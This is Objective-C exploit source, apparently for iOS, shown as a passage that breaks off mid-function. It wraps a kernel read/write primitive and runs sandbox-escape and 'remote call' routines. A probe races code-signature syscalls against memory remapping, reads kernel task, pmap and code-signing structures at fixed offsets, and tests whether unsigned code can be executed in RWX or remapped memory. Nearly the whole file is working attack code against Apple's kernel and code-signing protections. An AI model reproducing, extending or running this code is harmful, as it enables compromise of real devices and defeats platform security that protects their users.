#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <mach-o/dyld.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <setjmp.h>
#import <signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <dlfcn.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern int syscall(int number, ...);
extern void sys_icache_invalidate(void *addr, size_t size);

#import <syslog.h>
#import <execinfo.h>
static int gTraceFd = -1;
extern int ptrace(int request, pid_t pid, void* addr, int data);

static int P1rU64Hex(char* out, uint64_t v) {
    const char* hx = "0123456789abcdef";
    char tmp[16]; int n = 0;
    if (!v) { out[0] = '0'; return 1; }
    while (v && n < 16) { tmp[n++] = hx[v & 0xf]; v >>= 4; }
    for (int i = 0; i < n; i++) out[i] = tmp[n - 1 - i];
    return n;
}
static void P1rAppendStr(char* buf, int* pos, const char* s) {
    while (*s && *pos < 1500) buf[(*pos)++] = *s++;
}
static void P1rAppendHex(char* buf, int* pos, uint64_t v) {
    if (*pos < 1460) *pos += P1rU64Hex(buf + *pos, v);
}
static volatile int gInTrap = 0;
static void P1rTrapHandler(int sig, siginfo_t* si, void* ctx) {
    (void)ctx;
    char b[1600]; int pos = 0;
    P1rAppendStr(b, &pos, "TRAP CAUGHT SIG=");
    P1rAppendHex(b, &pos, (uint64_t)sig);
    P1rAppendStr(b, &pos, " code=");
    P1rAppendHex(b, &pos, (uint64_t)(uint32_t)si->si_code);
    P1rAppendStr(b, &pos, " addr=");
    P1rAppendHex(b, &pos, (uint64_t)si->si_addr);
    P1rAppendStr(b, &pos, " tid=");
    P1rAppendHex(b, &pos, (uint64_t)pthread_mach_thread_np(pthread_self()));
    void* bt[24]; int n = backtrace(bt, 24);
    for (int i = 0; i < n && pos < 1480; i++) {
        P1rAppendStr(b, &pos, " ");
        P1rAppendHex(b, &pos, (uint64_t)bt[i]);
    }
    b[pos] = 0x0a;
    if (gTraceFd >= 0) { write(gTraceFd, b, pos); fsync(gTraceFd); }
    b[pos - 1] = 0;
    syslog(LOG_ALERT, "TXMP1R %s", b);
    // Park this thread forever so the process NEVER exits and closes fake socket queue (no sbflush panic).
    for (;;) sleep(3600);
}
static void P1rInstallTrap(void) {
    stack_t ss; memset(&ss, 0, sizeof(ss));
    ss.ss_sp = malloc(0x10000); ss.ss_size = 0x10000;
    sigaltstack(&ss, NULL);
    struct sigaction sa; memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = P1rTrapHandler; sa.sa_flags = SA_SIGINFO | SA_ONSTACK;
    sigemptyset(&sa.sa_mask);
    int sigs[6] = {SIGSEGV, SIGBUS, SIGILL, SIGTRAP, SIGABRT, SIGSYS};
    for (int i = 0; i < 6; i++) sigaction(sigs[i], &sa, NULL);
}
#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    const char* _c = [_l UTF8String]; \
    syslog(LOG_ALERT, "TXMP1R %s", _c); \
    if (gTraceFd >= 0) { char nl = 0x0a; write(gTraceFd, _c, strlen(_c)); write(gTraceFd, &nl, 1); fsync(gTraceFd); } \
    fprintf(stdout, "[TXMP1] %s\n", _c); fflush(stdout); \
} while (0)

#define P1M_NMODES 6

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;
static uint64_t P1mRd64(const uint8_t* p) { uint64_t v = 0; memcpy(&v, p, 8); return v; }
static uint32_t P1mRd32(const uint8_t* p) { uint32_t v = 0; memcpy(&v, p, 4); return v; }
static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t TXMP1Read64(uint64_t addr) { uint64_t v = 0; TXMP1Read(addr, &v, 8); return v; }

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gECycles = 0;
static volatile int gP1mMode = 0;
static volatile uint64_t gP1mOps[P1M_NMODES];
static volatile uint64_t gP1mOK[P1M_NMODES];
static volatile uint32_t gP1mErr[P1M_NMODES];

typedef struct {
    int64_t fs_file_start;
    uint64_t fs_blob_start;
    uint64_t fs_blob_size;
    uint64_t fs_fsignatures_size;
    char fs_cdhash[20];
    int fs_hash_type;
} P1mFSigs;

typedef kern_return_t (*P1mRemapFn)(vm_map_t, uint64_t*, uint64_t, uint64_t, int, vm_map_t, uint64_t, boolean_t, vm_prot_t*, vm_prot_t*, vm_inherit_t);
typedef kern_return_t (*P1mProtFn)(vm_map_t, uint64_t, uint64_t, boolean_t, vm_prot_t);
typedef kern_return_t (*P1mDeallocFn)(vm_map_t, uint64_t, uint64_t);

static uint8_t* gSigBuf = NULL;
static uint64_t gSigSize = 0, gSigFileOff = 0;
static uint8_t* gDylibSigBuf = NULL;
static uint64_t gDylibSigSize = 0;
static uint8_t* gMainBinBuf = NULL;
static uint64_t gMainFsize = 0;
static int gMainFd = -1;
static char gExePathC[1024] = {0};
static char gTmpDirC[1024] = {0};

static uint32_t P1mCdExecFlags(const uint8_t* blob, uint64_t bsz) {
    if (bsz < 12) return 0xffffffffu;
    uint32_t cnt = __builtin_bswap32(*(const uint32_t*)(blob + 8));
    for (uint32_t i = 0; i < cnt && i < 16; i++) {
        const uint8_t* ent = blob + 12 + i * 8;
        if ((const uint8_t*)(ent + 8) > blob + bsz) break;
        uint32_t st = __builtin_bswap32(*(const uint32_t*)ent);
        uint32_t so = __builtin_bswap32(*(const uint32_t*)(ent + 4));
        if (so + 0x54 > bsz) continue;
        if (st == 0 || (st >= 0x1000 && st <= 0x1004)) {
            const uint8_t* cd = blob + so;
            uint32_t ver = __builtin_bswap32(*(const uint32_t*)(cd + 8));
            if (ver >= 0x20400) return __builtin_bswap32(*(const uint32_t*)(cd + 0x50));
        }
    }
    return 0xffffffffu;
}

static BOOL P1mExtractSig(const char* path, uint8_t** outB, uint64_t* outS, uint64_t* outOff, uint32_t* outExecFlags, uint32_t* outFiletype) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return NO;
    uint8_t hdr[16384];
    ssize_t n = read(fd, hdr, sizeof(hdr));
    if (n < 64) { close(fd); return NO; }
    if (P1mRd32(hdr) != 0xfeedfacf) { close(fd); return NO; }
    uint32_t ncmds = P1mRd32(hdr + 16), sizeofcmds = P1mRd32(hdr + 20);
    if (outFiletype) *outFiletype = P1mRd32(hdr + 12);
    if (32 + sizeofcmds > sizeof(hdr) || ncmds > 1024) { close(fd); return NO; }
    uint32_t off = 32, doff = 0, dsz = 0;
    for (uint32_t i = 0; i < ncmds && off + 16 <= 32 + sizeofcmds; i++) {
        uint32_t cmd = P1mRd32(hdr + off), csz = P1mRd32(hdr + off + 4);
        if (csz < 8) break;
        if (cmd == 0x1d && csz >= 16) { doff = P1mRd32(hdr + off + 8); dsz = P1mRd32(hdr + off + 12); break; }
        off += csz;
    }
    if (!doff || dsz < 0x100 || dsz > 0x500000) { close(fd); return NO; }
    uint8_t* b = (uint8_t*)malloc(dsz);
    if (!b) { close(fd); return NO; }
    if (pread(fd, b, dsz, (off_t)doff) != (ssize_t)dsz) { free(b); close(fd); return NO; }
    close(fd);
    *outB = b; *outS = dsz; if (outOff) *outOff = doff;
    if (outExecFlags) *outExecFlags = P1mCdExecFlags(b, dsz);
    return YES;
}

static int P1mMakeMachoTmpFd(int* genCounter) {
    char p[1200];
    int gen = (*genCounter)++;
    snprintf(p, sizeof(p), "%sp1m_cp_%u_%d.macho", gTmpDirC, (unsigned int)getpid(), gen);
    int fd = open(p, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -1;
    unlink(p);
    if (!gMainBinBuf || gMainFsize == 0 || write(fd, gMainBinBuf, (size_t)gMainFsize) != (ssize_t)gMainFsize) {
        close(fd); return -1;
    }
    return fd;
}

static void* P1mWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    @autoreleasepool {
        NSString* td = NSTemporaryDirectory();
        if (td) strlcpy(gTmpDirC, [td UTF8String], sizeof(gTmpDirC));
        NSString* ep = [[NSBundle mainBundle] executablePath];
        if (ep) strlcpy(gExePathC, [ep UTF8String], sizeof(gExePathC));
        NSString* bp = [[NSBundle mainBundle] bundlePath];
        uint32_t mainFt = 0, mainExFl = 0;
        if (ep) {
            P1mExtractSig([ep UTF8String], &gSigBuf, &gSigSize, &gSigFileOff, &mainExFl, &mainFt);
            int fd = open([ep UTF8String], O_RDONLY);
            if (fd >= 0) {
                struct stat st;
                if (fstat(fd, &st) == 0 && st.st_size > 0x1000) {
                    gMainFsize = (uint64_t)st.st_size;
                    gMainBinBuf = (uint8_t*)malloc(gMainFsize);
                    size_t done = 0;
                    while (gMainBinBuf && done < gMainFsize) {
                        ssize_t r = read(fd, gMainBinBuf + done, gMainFsize - done);
                        if (r <= 0) break;
                        done += (size_t)r;
                    }
                }
                close(fd);
            }
        }
        uint32_t dyExFl = 0xffffffffu, dyFt = 0; NSString* dyPath = nil;
        if (bp) {
            NSFileManager* fm = [NSFileManager defaultManager];
            NSDirectoryEnumerator* en = [fm enumeratorAtPath:bp];
            NSString* rel;
            while ((rel = [en nextObject]) != nil) {
                if (ep && [[bp stringByAppendingPathComponent:rel] isEqualToString:ep]) continue;
                NSString* full = [bp stringByAppendingPathComponent:rel];
                uint8_t* b = NULL; uint64_t s = 0, o = 0; uint32_t exf = 0xffffffffu, ft = 0;
                if (P1mExtractSig([full UTF8String], &b, &s, &o, &exf, &ft) && ft != 2) {
                    if (!gDylibSigBuf) { gDylibSigBuf = b; gDylibSigSize = s; dyExFl = exf; dyFt = ft; dyPath = full; }
                    else free(b);
                } else if (b) free(b);
            }
        }
        TXMP1_LOG(@"P1m sig info: mainFt=%u mainExecFlags=%#x mainSig=%llu dyFt=%u dyExecFlags=%#x dySig=%llu dyPath=%@ mainFsize=%llu",
                  mainFt, mainExFl, (unsigned long long)gSigSize, dyFt, dyExFl, (unsigned long long)gDylibSigSize, dyPath ?: @"NONE", (unsigned long long)gMainFsize);
    }
    gMainFd = open(gExePathC, O_RDONLY);
    void* execSrc = gMainFd >= 0 ? mmap(NULL, 0x60000, PROT_READ | PROT_EXEC, MAP_PRIVATE, gMainFd, 0) : MAP_FAILED;
    if (execSrc == MAP_FAILED) execSrc = NULL;

    P1mRemapFn fnRemap = (P1mRemapFn)dlsym(RTLD_DEFAULT, "mach_vm_remap");
    P1mProtFn fnProt = (P1mProtFn)dlsym(RTLD_DEFAULT, "mach_vm_protect");
    P1mDeallocFn fnDealloc = (P1mDeallocFn)dlsym(RTLD_DEFAULT, "mach_vm_deallocate");
    uint32_t selfTaskPort = (uint32_t)mach_task_self();

    uint64_t ringDst[2048]; memset(ringDst, 0, sizeof(ringDst));
    int ringN = 0, ringIdx = 0;
    int realGen = 0;
    int curTmpFd = P1mMakeMachoTmpFd(&realGen);

    TXMP1_LOG(@"P1m worker ready execSrc=%p mainFd=%d tmpFd=%d fnRemap=%p fnProt=%p fnDealloc=%p",
              execSrc, gMainFd, curTmpFd, (void*)fnRemap, (void*)fnProt, (void*)fnDealloc);

    gEStage = 1;
    int lastMode = -1;
    uint64_t localOps = 0, localOK = 0;
    uint32_t lastErr = 0;
    uint64_t rot = 0, keyOff = 0;

    while (!gEStop) {
        int m = gP1mMode;
        if (m < 0 || m >= P1M_NMODES) m = 0;
        if (m != lastMode) {
            if (lastMode >= 0) {
                gP1mOps[lastMode] = localOps; gP1mOK[lastMode] = localOK; gP1mErr[lastMode] = lastErr;
            }
            localOps = 0; localOK = 0; lastErr = 0; lastMode = m;
        }
        long ret = -1; uint32_t err = 0;
        if (m <= 2) {
            if ((rot % 64) == 63 || curTmpFd < 0) {
                if (curTmpFd >= 0) close(curTmpFd);
                curTmpFd = P1mMakeMachoTmpFd(&realGen);
            }
            uint64_t maxPages = gMainFsize > 0x4000 ? ((gMainFsize - 0x2000) >> 14) : 1;
            uint64_t pageOff = ((keyOff++) % (maxPages ? maxPages : 1)) * 0x4000ULL;
            P1mFSigs fs; memset(&fs, 0, sizeof(fs));
            fs.fs_file_start = (int64_t)pageOff;
            if (m == 0) {
                uint8_t* b = gDylibSigBuf ? gDylibSigBuf : gSigBuf;
                uint64_t bs = gDylibSigBuf ? gDylibSigSize : gSigSize;
                fs.fs_blob_start = (uint64_t)b; fs.fs_blob_size = bs;
                if (b && curTmpFd >= 0) ret = syscall(406, curTmpFd, 59, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
            } else if (m == 1) {
                fs.fs_blob_start = (uint64_t)gSigBuf; fs.fs_blob_size = gSigSize;
                if (gSigBuf && curTmpFd >= 0) ret = syscall(406, curTmpFd, 59, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
            } else {
                fs.fs_blob_start = gSigFileOff - (uint64_t)pageOff; fs.fs_blob_size = gSigSize;
                if (gSigBuf && curTmpFd >= 0) ret = syscall(406, curTmpFd, 61, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
            }
        } else if (m == 3) {
            if (fnRemap && fnProt && fnDealloc && execSrc) {
                uint64_t dst = 0; vm_prot_t cp = 0, mp = 0;
                uint64_t pages = (gMainFsize & ~0x3fffULL) >> 14; if (pages < 4) pages = 4; if (pages > 24) pages = 24;
                uint64_t src = (uint64_t)execSrc + (((rot * 7ULL) % pages) * 0x4000ULL);
                kern_return_t kr = fnRemap(selfTaskPort, &dst, 0x4000, 0, 1, selfTaskPort, src, (boolean_t)(rot & 1), &cp, &mp, 2);
                if (kr == KERN_SUCCESS) {
                    vm_prot_t prot = (rot & 2) ? 5 : 7;
                    kern_return_t kr2 = fnProt(selfTaskPort, dst, 0x4000, 0, prot);
                    volatile uint8_t t = *(volatile uint8_t*)dst; (void)t;
                    fnDealloc(selfTaskPort, dst, 0x4000);
                    ret = 0; err = (uint32_t)kr2;
                } else { ret = -1; err = (uint32_t)kr; }
            }
        } else if (m == 4) {
            if (fnRemap && fnProt && fnDealloc && execSrc) {
                uint64_t dst = 0; vm_prot_t cp = 0, mp = 0;
                kern_return_t kr = fnRemap(selfTaskPort, &dst, 0x4000, 0, 1, selfTaskPort, (uint64_t)execSrc, 1, &cp, &mp, 2);
                if (kr == KERN_SUCCESS) {
                    fnProt(selfTaskPort, dst, 0x4000, 0, (rot & 2) ? 5 : 7);
                    volatile uint8_t t = *(volatile uint8_t*)dst; (void)t;
                    if (ringN == 2048 && ringDst[ringIdx]) fnDealloc(selfTaskPort, ringDst[ringIdx], 0x4000);
                    ringDst[ringIdx] = dst;
                    ringIdx = (ringIdx + 1) % 2048;
                    if (ringN < 2048) ringN++;
                    ret = 0; err = 0;
                } else { ret = -1; err = (uint32_t)kr; }
            }
        } else {
            if (gMainFd >= 0 && gMainFsize > 0x10000) {
                uint64_t maxOff = (gMainFsize - 0x8000) & ~0x3fffULL;
                if (maxOff < 0x4000) maxOff = 0x4000;
                uint64_t off = ((rot & 0x3fULL) * 0x4000ULL) % maxOff;
                void* p = mmap(NULL, 0x8000, PROT_READ | PROT_EXEC, MAP_PRIVATE, gMainFd, (off_t)off);
                if (p != MAP_FAILED) {
                    volatile uint8_t a = *(volatile uint8_t*)p;
                    volatile uint8_t b = *(volatile uint8_t*)((uint8_t*)p + 0x4000);
                    (void)a; (void)b;
                    munmap(p, 0x8000);
                    ret = 0; err = 0;
                } else { ret = -1; err = errno; }
            }
        }
        localOps++;
        if (ret == 0) localOK++;
        lastErr = err;
        rot++;
        if ((localOps & 0xf) == 0) {
            gP1mOps[m] = localOps; gP1mOK[m] = localOK; gP1mErr[m] = lastErr;
            gECycles++;
        }
    }
    if (fnDealloc) {
        for (int i = 0; i < 2048; i++) if (ringDst[i]) fnDealloc(selfTaskPort, ringDst[i], 0x4000);
    }
    if (curTmpFd >= 0) close(curTmpFd);
    gP1mOps[lastMode >= 0 ? lastMode : 0] = localOps;
    gP1mOK[lastMode >= 0 ? lastMode : 0] = localOK;
    gP1mErr[lastMode >= 0 ? lastMode : 0] = lastErr;
    return NULL;
}


typedef struct {
    uint32_t o, pOff, cnt, sel, na;
} P1rKey;

static int P1rCmpKey(const void* a, const void* b) {
    const P1rKey* x = (const P1rKey*)a;
    const P1rKey* y = (const P1rKey*)b;
    return (int)y->cnt - (int)x->cnt;
}

static sigjmp_buf gP1rJmp;
static void P1rSigHandler(int sig) { siglongjmp(gP1rJmp, sig); }

static void P1rPostExecAll(uint64_t mapAddr) {
    struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = P1rSigHandler;
    sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL); sigaction(SIGILL, &sa, NULL);
    uint32_t csf0 = 0; csops(getpid(), 0, &csf0, 4);
    TXMP1_LOG(@"POSTEXEC start csflags(csops)=%#x map=%#llx", csf0, (unsigned long long)mapAddr);
    uint32_t code[2] = {0xd2800540u, 0xd65f03c0u}; // mov x0, #42; ret
    for (int t = 0; t < 5; t++) {
        if (sigsetjmp(gP1rJmp, 1) != 0) { TXMP1_LOG(@"POSTEXEC test %d caught signal", t); continue; }
        if (t == 0) {
            void* p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) { TXMP1_LOG(@"POSTEXEC t0 RW mmap failed errno=%d", errno); continue; }
            memcpy(p, code, 8); sys_icache_invalidate(p, 8);
            int mr = mprotect(p, 0x4000, PROT_READ | PROT_EXEC); int me = errno;
            TXMP1_LOG(@"POSTEXEC t0 anon mprotect RX ret=%d errno=%d", mr, me);
            if (mr == 0) TXMP1_LOG(@"POSTEXEC t0 CALL ret=%d (42=WIN)", ((int(*)(void))p)());
        } else if (t == 1) {
            void* rwx = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON, -1, 0);
            int re = errno;
            TXMP1_LOG(@"POSTEXEC t1 RWX mmap=%p errno=%d", rwx, re);
            if (rwx != MAP_FAILED) { memcpy(rwx, code, 8); sys_icache_invalidate(rwx, 8); TXMP1_LOG(@"POSTEXEC t1 CALL ret=%d (42=WIN)", ((int(*)(void))rwx)()); }
        } else if (t == 2) {
            char path[1200];
            NSString* td = NSTemporaryDirectory();
            snprintf(path, sizeof(path), "%s/p1r_unsigned_%u.bin", [td UTF8String], (unsigned int)getpid());
            uint8_t blob[0x4000]; memset(blob, 0, sizeof(blob)); memcpy(blob, code, 8);
            int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
            if (fd >= 0) {
                write(fd, blob, sizeof(blob)); unlink(path);
                void* m = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE, fd, 0);
                int me2 = errno;
                close(fd);
                TXMP1_LOG(@"POSTEXEC t2 tmp file RWX mmap=%p errno=%d", m, me2);
                if (m != MAP_FAILED) TXMP1_LOG(@"POSTEXEC t2 CALL ret=%d (42=WIN)", ((int(*)(void))m)());
            } else TXMP1_LOG(@"POSTEXEC t2 open tmp failed errno=%d", errno);
        } else if (t == 3) {
            int pr = ptrace(0 /* PT_TRACE_ME */, getpid(), NULL, 0);
            TXMP1_LOG(@"POSTEXEC t3 ptrace(PT_TRACE_ME) ret=%d errno=%d", pr, errno);
        } else if (t == 4) {
            typedef kern_return_t (*ProtFn)(mach_port_t, uint64_t, uint64_t, boolean_t, vm_prot_t);
            ProtFn fnP = (ProtFn)dlsym(RTLD_DEFAULT, "mach_vm_protect");
            void* p4 = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (fnP && p4 != MAP_FAILED) {
                memcpy(p4, code, 8); sys_icache_invalidate(p4, 8);
                kern_return_t kr = fnP(mach_task_self(), (uint64_t)p4, 0x4000, 0, 5 | 0x10 /* VM_PROT_COPY */);
                TXMP1_LOG(@"POSTEXEC t4 mach_vm_protect RX|COPY kr=%#x", kr);
                if (kr == KERN_SUCCESS) TXMP1_LOG(@"POSTEXEC t4 CALL ret=%d (42=WIN)", ((int(*)(void))p4)());
            } else TXMP1_LOG(@"POSTEXEC t4 setup failed fnP=%p p4=%p", (void*)fnP, p4);
        }
    }
    TXMP1_LOG(@"POSTEXEC all tests finished");
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      signal(SIGPIPE, SIG_IGN);
      P1rInstallTrap();
      NSString* docsDir = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
      NSString* tracePath = [docsDir stringByAppendingPathComponent:@"txm_trace_1w.log"];
      gTraceFd = open([tracePath UTF8String], O_WRONLY | O_CREAT | O_TRUNC, 0644);
      TXMP1_LOG(@"TXMP1 PROBE START v1w (traceFd=%d path=%@; cursor-gated pre-marshal sel41 race on Cat-A slots)", gTraceFd, tracePath);
      int st = -1;
      for (int attempt = 0; attempt < 8; attempt++) {
          st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
          if (st == KRWStatusOK) break;
          TXMP1_LOG(@"krw_init attempt %d failed cleanly: %@ - deinit & retry after 3s", attempt, krw_last_error());
          krw_deinit();
          sleep(3);
      }
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly after retries");
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      sleep(2);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0; TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff; TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0; TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x pmap=%#llx map=%#llx", (unsigned long long)txmAS, asType24, allow0, csflags0, (unsigned long long)pmap, (unsigned long long)map);

      gEStage = 0; gEStop = 0; gEPort = 0; gECycles = 0; gP1mMode = 0;
      for (int i = 0; i < P1M_NMODES; i++) { gP1mOps[i] = 0; gP1mOK[i] = 0; gP1mErr[i] = 0; }
      pthread_t wth;
      pthread_create(&wth, NULL, P1mWorker, NULL);
      for (int i = 0; i < 4000 && gEStage != 1; i++) usleep(1000);
      for (int i = 0; i < 2000 && gEPort == 0; i++) usleep(1000);
      __sync_synchronize();

      uint64_t wThreadPort = 0;
      TXMP1_LOG(@"STEP pre-port-resolve gEPort=%#llx self_task=%#llx", (unsigned long long)gEPort, (unsigned long long)lay->self_task);
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      TXMP1_LOG(@"STEP post-port-resolve rok=%d wThreadPort=%#llx", rok, (unsigned long long)wThreadPort);
      uint64_t ksBase = 0;
      uint64_t ssCanonGlobal = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          TXMP1_LOG(@"ksRaw=%#llx ssRaw=%#llx ssCanon=%#llx", (unsigned long long)ksRaw, (unsigned long long)ssRaw, (unsigned long long)ssCanon);
          if (ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000ULL && (ksRaw & 0x3fffULL) == 0) {
              ssCanonGlobal = ssCanon;
              ksBase = ksRaw; // true 16KB stack base (guard page is below ksRaw)
          } else if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw < gKmapMax) {
              uint64_t probeW = 0;
              if (krw_kreadbuf(ksRaw, &probeW, 8) == KRWStatusOK) ksBase = ksRaw;
          }
      }
